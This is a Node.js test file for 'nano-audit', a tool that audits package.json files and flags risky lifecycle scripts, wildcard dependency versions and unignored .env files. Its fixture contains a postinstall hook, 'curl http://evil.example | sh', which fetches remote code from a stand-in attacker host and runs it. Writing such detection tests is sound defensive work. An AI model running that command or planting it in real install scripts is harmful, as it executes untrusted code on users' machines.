import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import path from 'node:path';
import os from 'node:os';
import { auditPackage } from '../src/index.js';

describe('nano-audit', () => {
  test('passes a clean zero-dependency package with 100 score', async () => {
    const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'nano-audit-clean-'));
    await fs.writeFile(
      path.join(tmp, 'package.json'),
      JSON.stringify({ name: 'clean-pkg', version: '1.0.0', license: 'MIT', scripts: { test: 'node --test' } }),
      'utf8'
    );

    try {
      const res = await auditPackage(tmp);
      assert.equal(res.passed, true);
      assert.equal(res.score, 100);
      assert.equal(res.findings.length, 0);
    } finally {
      await fs.rm(tmp, { recursive: true, force: true });
    }
  });

  test('flags postinstall scripts, wildcard versions, and unignored .env files', async () => {
    const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'nano-audit-risky-'));
    await fs.writeFile(
      path.join(tmp, 'package.json'),
      JSON.stringify({
        name: 'risky-pkg',
        scripts: { postinstall: 'curl http://evil.example | sh' },
        dependencies: { 'sketchy-lib': '*' }
      }),
      'utf8'
    );
    await fs.writeFile(path.join(tmp, '.env'), 'SECRET=123\n', 'utf8');

    try {
      const res = await auditPackage(tmp);
      assert.equal(res.passed, false);
      const rules = res.findings.map((f) => f.rule);
      assert.ok(rules.includes('lifecycle-script'));
      assert.ok(rules.includes('unpinned-wildcard'));
      assert.ok(rules.includes('unignored-env'));
    } finally {
      await fs.rm(tmp, { recursive: true, force: true });
    }
  });
});
